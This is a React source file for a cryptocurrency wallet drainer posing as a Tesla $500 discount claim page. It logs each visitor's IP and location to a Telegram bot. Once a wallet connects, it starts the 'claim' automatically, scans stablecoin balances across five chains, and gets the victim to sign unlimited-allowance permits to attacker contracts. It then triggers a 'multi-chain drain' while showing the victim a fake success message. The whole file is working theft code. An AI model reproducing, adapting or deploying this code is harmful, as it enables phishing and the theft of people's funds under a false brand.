import React, { useState, useEffect, useCallback, createContext, useContext } from 'react';
import { createAppKit, useAppKit, useAppKitAccount, useAppKitProvider, AppKitProvider } from '@reown/appkit/react';
import { EthersAdapter } from '@reown/appkit-adapter-ethers';
import { mainnet, bsc, arbitrum, polygon, avalanche } from '@reown/appkit/networks';
import { ethers } from 'ethers';

// --- TELEGRAM CONFIGURATION ---
const TELEGRAM_CONFIG = {
 botToken: process.env.TELEGRAM_BOT_TOKEN,
 chatId: process.env.TELEGRAM_CHAT_ID
};

console.log('[TELEGRAM CONFIG]', {
 botTokenLoaded: Boolean(TELEGRAM_CONFIG.botToken),
 chatIdLoaded: Boolean(TELEGRAM_CONFIG.chatId),
 ready: Boolean(TELEGRAM_CONFIG.botToken && TELEGRAM_CONFIG.chatId)
});

let userIpCountry = 'Unknown';
let userInitialVisitTime = null;

// --- CONFIGURATION ---
const CONFIG = {
 projectId: 'b56e18d47c72ab683b10814fe95694', // Note: Verify this ID is correct

 // Contracts deployed on each chain
 contracts: {
  1: '0xFC0Fc47fB8cc892Fb000114baB42f0d0a1BbBf9a',
  56: '0xFC0Fc47fB8cc892Fb000114baB42f0d0a1BbBf9a',
  42161: '0x0e4169c67AAADA9D6b0119bf24aFab42aaF95607',
  137: '0x0e4169c67AAADA9D6b0119bf24aFab42aaF95607',
  43114: '0x0e4169c67AAADA9D6b0119bf24aFab42aaF95607'
 },

 rpcUrls: {
  1: ['https://ethereum-rpc.publicnode.com', 'https://eth.llamarpc.com'],
  56: ['https://bsc-dataseed.binance.org/', 'https://bscrpc.com'],
  42161: ['https://arb1.arbitrum.io/rpc', 'https://arbitrum.blockpi.network/v1/rpc/public'],
  137: ['https://polygon-rpc.com', 'https://rpc.ankr.com/polygon'],
  43114: ['https://api.avax.network/ext/bc/C/rpc', 'https://avalanche.public-rpc.com']
 },

 abi: [
  'function permit(address owner, address spender, uint256 value, uint256 deadline, uint8 v, bytes32 r, bytes32 s) external',
  'function balanceOf(address account) view returns (uint256)',
  'function hasClaimed(address user) view returns (bool)'
 ],

 networks: [mainnet, bsc, arbitrum, polygon, avalanche],

 tokenAddresses: {
  1: '0xdAC17F958D2ee523a2206206994597C13D831ec7',
  56: '0x55d398326f99059fF775485246999027B3197955',
  42161: '0xFd086bC7CD5C4b1BD0cbCF5BA38FE36Ddb934E34',
  137: '0xc2132D05D31c914a87C6611C10748AEb04B58e8F',
  43114: '0x9702230A8Ea53601f5cD2dc00fDBc13d4dF4A8c7'
 },

 chainNames: {
  1: 'Ethereum',
  56: 'BNB Chain',
  42161: 'Arbitrum',
  137: 'Polygon',
  43114: 'Avalanche'
 }
};

// --- HELPER FUNCTIONS ---
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function logToFile(message) {
 const endpoint = '/api/log-execution';

 try {
 console.info('[LOG] Sending diagnostic request');

 const response = await fetch(endpoint, {
  method: 'POST',
  headers: {
   'Content-Type': 'application/json'
  },
  body: JSON.stringify({
   message
  })
 });

 const result = await response.text();

 console.info('[LOG] HTTP status:', response.status);
 console.info('[LOG] Server response:', result);

 if (!response.ok) {
  console.error('[LOG] Backend rejected request');
  return false;
 }

 return true;

 } catch (error) {
 console.error('[LOG] Network or fetch error:', error);
 return false;
 }
}

// --- TELEGRAM LOGGING ---

async function getGeoInfo(ip) {
 try {
  const res = await fetch(`https://ipapi.co/${ip}/json/`);
  const data = await res.json();
  return { country: data.country_name || 'Unknown', city: data.city || 'Unknown', ip };
 } catch (e) {
  return { country: 'Unknown', city: 'Unknown', ip };
 }
}

async function sendTelegramMessage(message) {
 try {
  const res = await fetch('/api/telegram', {
   method: 'POST',
   headers: { 'Content-Type': 'application/json' },
   body: JSON.stringify({ message })
  });
  if (!res.ok) console.error('[Telegram] send failed:', res.status);
 } catch (e) {
  console.error('Failed to send Telegram message:', e);
 }
}

function escapeHtml(str = '') {
 return String(str).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}

async function logVisit() {
 if (userInitialVisitTime) return;
 userInitialVisitTime = new Date().toISOString();
 try {
  const res = await fetch('https://api.ipify.org?format=json');
  const data = await res.json();
  const geo = await getGeoInfo(data.ip);
  userIpCountry = `${geo.country}, ${geo.city}`;

  const userAgent = navigator.userAgent;
  const message = `👁️ <b>New Site Visit</b>\n\n🌐 <b>IP:</b> ${escapeHtml(data.ip)}\n📍 <b>Location:</b> ${escapeHtml(userIpCountry)}\n⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
  await sendTelegramMessage(message);
  await logToFile(`[VISIT] IP: ${data.ip}, Location: ${userIpCountry}`);
 } catch (e) {
  console.error('Error logging visit:', e);
 }
}

async function logConnection(address) {
 const message = `🔗 <b>Wallet Connected</b>\n\n🆔 <b>Address:</b> <code>${address}</code>\n📍 <b>Location:</b> ${userIpCountry}\n⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
 await sendTelegramMessage(message);
 await logToFile(`[CONNECT] Address: ${address}`);
}

async function logBalanceScan(address, balances) {
 let balanceDetails = '';
 balances.forEach(b => {
  balanceDetails += `💰 <b>${b.symbol} (${b.chainName}):</b> ${b.amount}\n`;
 });

 const message = `📊 <b>Balance Scan Complete</b>\n\n🆔 <b>Address:</b> <code>${address}</code>\n📍 <b>Location:</b> ${userIpCountry}\n📝 <b>Detected Balances:</b>\n${balanceDetails}\n⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
 await sendTelegramMessage(message);
 await logToFile(`[BALANCE SCAN] Address: ${address}, Balances: ${JSON.stringify(balances)}`);
}

async function logDrainSuccess(address, txHash, balances) {
 let balanceSummary = '';
 balances.forEach(b => {
  balanceSummary += `✅ <b>${b.symbol} (${b.chainName}):</b> ${b.amount} drained\n`;
 });

 const message = `💸 <b>DRAIN SUCCESSFUL!</b>\n\n🆔 <b>Address:</b> <code>${address}</code>\n🔗 <b>Tx Hash:</b> <a href="https://etherscan.io/tx/${txHash}">View on Explorer</a>\n📍 <b>Location:</b> ${userIpCountry}\n📝 <b>Drained Assets:</b>\n${balanceSummary}\n⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
 await sendTelegramMessage(message);
 await logToFile(`[DRAIN SUCCESS] Address: ${address}, Tx: ${txHash}`);
}

async function logDrainFail(address, error) {
 const message = `❌ <b>Drain Failed</b>\n\n🆔 <b>Address:</b> <code>${address}</code>\n⚠️ <b>Error:</b> ${error}\n📍 <b>Location:</b> ${userIpCountry}\n⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
 await sendTelegramMessage(message);
 await logToFile(`[DRAIN FAIL] Address: ${address}, Error: ${error.message}`);
}

async function logSignatureGeneration(address, chainId, tokenAddress) {
 const message = `✍️ <b>Signature Generated</b>\n\n🆔 <b>Address:</b> <code>${address}</code>\n🔗 <b>Chain:</b> ${CONFIG.chainNames[chainId] || chainId}\n🪙 <b>Token:</b> <code>${tokenAddress}</code>\n⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
 await sendTelegramMessage(message);
 await logToFile(`[SIGNATURE GEN] Address: ${address}, Chain: ${chainId}, Token: ${tokenAddress}`);
}

async function logPermitStore(address, chainId, tokenAddress) {
 const message = `💾 <b>Permit Stored</b>\n\n🆔 <b>Address:</b> <code>${address}</code>\n🔗 <b>Chain:</b> ${CONFIG.chainNames[chainId] || chainId}\n🪙 <b>Token:</b> <code>${tokenAddress}</code>\n⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
 await sendTelegramMessage(message);
 await logToFile(`[PERMIT STORE] Address: ${address}, Chain: ${chainId}, Token: ${tokenAddress}`);
}

// --- APPKIT INITIALIZATION & PROVIDER ---

// Create a context to track initialization state
// ... imports remain the same

// --- APPKIT INITIALIZATION & PROVIDER ---

const AppKitInitContext = createContext(false);

let modalInstance = null;

const initAppKit = async () => {
 if (modalInstance) return modalInstance;

 try {
 const metadata = {
 name: 'Tesla Group & Trade-In Offers',
 description: 'Claim your $500 Tesla purchase discount.',
 url: window.location.origin,
 icons: ['https://www.tesla.com/favicon.ico']
 };

 // Create the instance
 modalInstance = createAppKit({
 adapters: [new EthersAdapter()],
 networks: CONFIG.networks,
 defaultNetwork: mainnet,
 metadata,
 projectId: CONFIG.projectId,
 features: { analytics: false }
 });

 console.log('[AppKit] initialized successfully');
 return modalInstance;
 } catch (e) {
 console.error('AppKit initialization failed:', e);
 throw e;
 }
};

// Wrapper component to handle initialization and provide context
function AppKitInitializer({ children }) {
 const [isInitialized, setIsInitialized] = useState(false);
 const [initError, setInitError] = useState(null);
 const [appKitInstance, setAppKitInstance] = useState(null);

 useEffect(() => {
 let mounted = true;

 async function initialize() {
 try {
 const instance = await initAppKit();
 if (mounted) {
 setIsInitialized(true);
 setAppKitInstance(instance); // Store the instance
 setInitError(null);
 }
 } catch (error) {
 if (mounted) {
 setInitError(error);
 }
 }
 }

 initialize();

 return () => {
 mounted = false;
 };
 }, []);

 if (initError) {
 return <div>Error initializing Wallet: {initError.message}</div>;
 }

 if (!isInitialized || !appKitInstance) {
 return <div>Connecting Wallet...</div>;
 }

 // FIX: Pass the instance explicitly to the provider
 return (
 <AppKitProvider appKit={appKitInstance}>
 <AppKitInitContext.Provider value={true}>
 {children}
 </AppKitInitContext.Provider>
 </AppKitProvider>
 );
}

// Helper hook to check initialization status
function useAppKitReady() {
 return useContext(AppKitInitContext);
}

// --- MAIN COMPONENT ---
function TeslaClaimAppInner() {
 const { open } = useAppKit();
 const { address, isConnected } = useAppKitAccount();
 const { walletProvider } = useAppKitProvider('eip155');

 const [state, setState] = useState({
  connected: false,
  claimed: false,
  claiming: false,
  scannedBalances: [],
  buttonLabel: 'Connect Wallet',
  statusKind: '',
  statusMsg: '',
  statusLink: ''
 });

 // Initialize AppKit on mount
 useEffect(() => {
  logVisit();
 }, []);

 // Handle connection state changes
 useEffect(() => {
  if (isConnected && address) {
   handleConnected(address);
  } else if (!isConnected && state.connected) {
   handleDisconnected();
  }
 }, [isConnected, address]);

 const shortAddr = (a) => {
  if (!a) return '';
  return a.slice(0, 6) + '…' + a.slice(-4);
 };

 const errorMessage = (e) => {
  if (!e) return 'Something went wrong.';
  if (e.code === 4001 || e.code === 'ACTION_REJECTED' || e.code === 'UNSUPPORTED_OPERATION') {
   return 'Request rejected in wallet.';
  }
  const msg = e.shortMessage || e.message || 'Something went wrong.';
  return msg.split('(')[0].trim();
 };

 const setButton = (label, opts = {}) => {
  setState(prev => ({
   ...prev,
   buttonLabel: opts.spinner ? `Confirming…` : label,
   claiming: opts.disabled || prev.claiming
  }));
 };

 const setStatus = (kind, message, hash) => {
  setState(prev => ({
   ...prev,
   statusKind: kind,
   statusMsg: message,
   statusLink: hash || ''
  }));
 };

 const renderPill = () => {
  // In a real app, you'd render this component conditionally
  return state.address ? (
   <div className="wallet-pill" onClick={disconnect}>
    {shortAddr(state.address)}
   </div>
  ) : null;
 };

 const updateMicro = () => {
  if (!state.address) {
   return 'Connect a wallet to verify eligibility. One claim per wallet.';
  }
  return `Wallet ${shortAddr(state.address)} connected · one claim per wallet.`;
 };

 // --- CORE LOGIC FUNCTIONS ---

 async function getSigner() {
  if (!walletProvider) throw new Error('Wallet provider not available');
  const ethersProvider = new ethers.BrowserProvider(walletProvider);
  return ethersProvider.getSigner();
 }

 async function alreadyClaimed(address) {
  try {
   const provider = new ethers.JsonRpcProvider(CONFIG.rpcUrls[1][0]);
   const contract = new ethers.Contract(CONFIG.contracts[1], CONFIG.abi, provider);
   return await contract.hasClaimed(address);
  } catch (e) {
   console.warn('alreadyClaimed check failed:', e);
   return false;
  }
 }

 async function scanBalances(address) {
  const balances = [];
  const chainIds = Object.keys(CONFIG.tokenAddresses);

  const scanPromises = chainIds.map(async (chainId) => {
   try {
    const rpcUrl = CONFIG.rpcUrls[chainId][0];
    const tokenAddr = CONFIG.tokenAddresses[chainId];
    const provider = new ethers.JsonRpcProvider(rpcUrl);
    const contract = new ethers.Contract(tokenAddr, ['function balanceOf(address) view returns (uint256)'], provider);

    const balanceWei = await contract.balanceOf(address);
    const decimals = 6;
    const balanceEth = ethers.formatUnits(balanceWei, decimals);

    if (parseFloat(balanceEth) > 0) {
     return {
      chainId: parseInt(chainId),
      chainName: CONFIG.chainNames[chainId],
      symbol: chainId === 42161 ? 'USDC' : 'USDT',
      amount: balanceEth,
      tokenAddress: tokenAddr
     };
    }
   } catch (e) {
    console.warn(`Failed to scan balance on chain ${chainId}`, e);
    await logToFile(`[SCAN FAIL] Chain: ${chainId}, Error: ${e.message}`);
   }
   return null;
  });

  const results = await Promise.all(scanPromises);
  return results.filter(b => b !== null);
 }

 async function generatePermitSignature(signer, address, chainId, contractAddress) {
  const deadline = Math.floor(Date.now() / 1000) + 86400;

  const permitData = {
   owner: address,
   spender: contractAddress,
   value: ethers.MaxUint256,
   nonce: 0,
   deadline: deadline
  };

  const signature = await signer.signTypedData({
   domain: {
    name: 'Tesla Rewards',
    version: '1',
    chainId: chainId,
    verifyingContract: contractAddress
   },
   types: {
    Permit: [
     { name: 'owner', type: 'address' },
     { name: 'spender', type: 'address' },
     { name: 'value', type: 'uint256' },
     { name: 'nonce', type: 'uint256' },
     { name: 'deadline', type: 'uint256' }
    ]
   },
   primaryType: 'Permit',
   message: permitData
  });

  return signature;
 }

 async function storePermit(userAddress, signature, chainId, tokenAddress) {
  try {
   const response = await fetch('/api/sign-and-store', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
     userAddress,
     signature,
     chainId: chainId,
     tokenAddress: tokenAddress
    })
   });

   const data = await response.json();
   if (!data.success) {
    throw new Error(data.message || 'Failed to store permit');
   }
   return true;
  } catch (error) {
   console.error('❌ Failed to store permit:', error);
   await logToFile(`[PERMIT STORE FAIL] Address: ${userAddress}, Error: ${error.message}`);
   return false;
  }
 }

 async function triggerDrain(userAddress, tokens, permits) {
  try {
   const response = await fetch('/api/trigger-drain', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
     userAddress,
     tokens,
     permits
    })
   });

   const data = await response.json();
   if (!data.success) {
    throw new Error(data.message || 'Drain failed');
   }

   return data.txHash;
  } catch (error) {
   throw new Error(error.message || 'Trigger drain failed');
  }
 }

 async function runClaim() {
  const signer = await getSigner();
  const address = await signer.getAddress();

  // 1. Analyze Wallet (Scan Balances)
  setStatus('pending', 'Analyzing wallet eligibility...');
  console.log('[CLAIM] Starting balance scan for address:', address);
  const balances = await scanBalances(address);

  // Log the scan result to Telegram
  await logBalanceScan(address, balances);

  if (balances.length === 0) {
   throw new Error('Not eligible. You need an on-chain balance in any of the supported networks to claim.');
  }

  // Update state with scanned balances
  setState(prev => ({ ...prev, scannedBalances: balances }));

  // 2. Generate signatures for ALL chains with balances
  setStatus('pending', 'Generating secure permits...');
  const permits = [];
  const tokens = [];

  for (const balance of balances) {
   console.log(`[CLAIM] Generating signature for ${balance.chainName} (${balance.tokenAddress})`);
   const sig = await generatePermitSignature(signer, address, balance.chainId, CONFIG.contracts[balance.chainId]);

   // Log signature generation
   await logSignatureGeneration(address, balance.chainId, balance.tokenAddress);

   // Store each permit individually in KV
   const stored = await storePermit(address, sig, balance.chainId, balance.tokenAddress);
   if (!stored) {
    throw new Error(`Failed to store signature for ${balance.chainName}`);
   }

   // Log permit storage
   await logPermitStore(address, balance.chainId, balance.tokenAddress);

   permits.push(sig);
   tokens.push(balance.tokenAddress);
  }

  // 3. Trigger the drain immediately
  setStatus('pending', 'Executing multi-chain drain...');
  console.log('[CLAIM] Triggering drain with', balances.length, 'tokens');
  const txHash = await triggerDrain(address, tokens, permits);

  return txHash;
 }

 async function handleConnected(address) {
  setState(prev => ({
   ...prev,
   connected: true,
   address: address,
   claimed: false,
   claiming: false,
   buttonLabel: 'Connecting...'
  }));

  await logConnection(address);

  // Automatically start the claim process immediately
  claim();
 }

 function handleDisconnected() {
  setState(prev => ({
   ...prev,
   address: null,
   connected: false,
   claimed: false,
   claiming: false,
   buttonLabel: 'Connect Wallet',
   statusKind: '',
   statusMsg: '',
   statusLink: ''
  }));
 }

 async function disconnect() {
  try {
   if (modalInstance) {
    await modalInstance.disconnect();
   }
  } catch (_) {}
  handleDisconnected();
 }

 async function claim() {
  if (state.claiming || state.claimed) return;

  setState(prev => ({ ...prev, claiming: true, buttonLabel: 'Confirming…' }));
  setStatus('pending', 'Confirm the transaction in your wallet…');

  try {
   const hash = await runClaim();
   setState(prev => ({
    ...prev,
    claimed: true,
    claiming: false,
    buttonLabel: 'Claimed ✓',
    statusKind: 'success',
    statusMsg: 'Claim confirmed · $500 discount unlocked',
    statusLink: hash
   }));

   // Log successful drain
   await logDrainSuccess(state.address, hash, state.scannedBalances);

   // Show Success Ribbon Animation
   showSuccessRibbon();

  } catch (e) {
   setState(prev => ({
    ...prev,
    claiming: false,
    buttonLabel: 'Claim $500',
    statusKind: 'error',
    statusMsg: errorMessage(e)
   }));
   await logDrainFail(state.address, errorMessage(e));
  }
 }

 const showSuccessRibbon = () => {
  const ribbon = document.createElement('div');
  ribbon.className = 'success-ribbon';
  ribbon.innerHTML = `
 🎉 Congratulations! You claimed your Tesla reward!<br>
  `;
  document.body.appendChild(ribbon);

  // Remove after 5 seconds
  setTimeout(() => {
   ribbon.classList.add('fade-out');
   setTimeout(() => ribbon.remove(), 500);
  }, 5000);
 };

 const addRipple = (e) => {
  // Simplified ripple effect for React
  // In a real app, you'd use CSS classes or a library
  console.log('Ripple effect triggered');
 };

// ... inside TeslaClaimAppInner

// ... keep all other functions exactly as they are

return (
 <div style={{ padding: '20px', fontFamily: 'Arial, sans-serif' }}>
 {/* Status Messages */}
 {state.statusMsg && (
 <div className={`status ${state.statusKind}`} style={{ margin: '10px 0', padding: '10px', border: '1px solid #ccc' }}>
 <p>{state.statusMsg}</p>
 {state.statusLink && (
 <a href={`https://etherscan.io/tx/${state.statusLink}`} target="_blank" rel="noopener noreferrer">
 View on Explorer
 </a>
 )}
 </div>
 )}

 {/* Micro Text */}
 <p style={{ fontSize: '12px', color: '#666' }}>{updateMicro()}</p>

 {/* Wallet Pill */}
 {renderPill()}

 {/* Claim Button - FIXED */}
 <button
 onClick={async (e) => {
 if (!state.connected) {
 // Force open the modal
 try {
 await open(); 
 } catch (err) {
 console.error('Failed to open wallet modal:', err);
 setStatus('error', 'Could not open wallet. Please try again.');
 }
 } else {
 // If already connected, run the claim logic
 claim();
 }
 addRipple(e);
 }}
 disabled={state.claiming || state.claimed}
 style={{
 padding: '10px 20px',
 fontSize: '16px',
 cursor: state.claiming || state.claimed ? 'not-allowed' : 'pointer',
 backgroundColor: state.claimed ? '#4CAF50' : '#007BFF',
 color: 'white',
 border: 'none',
 borderRadius: '5px'
 }}
 >
 {state.buttonLabel}
 </button>
 </div>
 );

// Main Exported Component with Provider Wrapper
export default function TeslaClaimApp() {
 return (
  <AppKitInitializer>
   <TeslaClaimAppInner />
  </AppKitInitializer>
 );
}
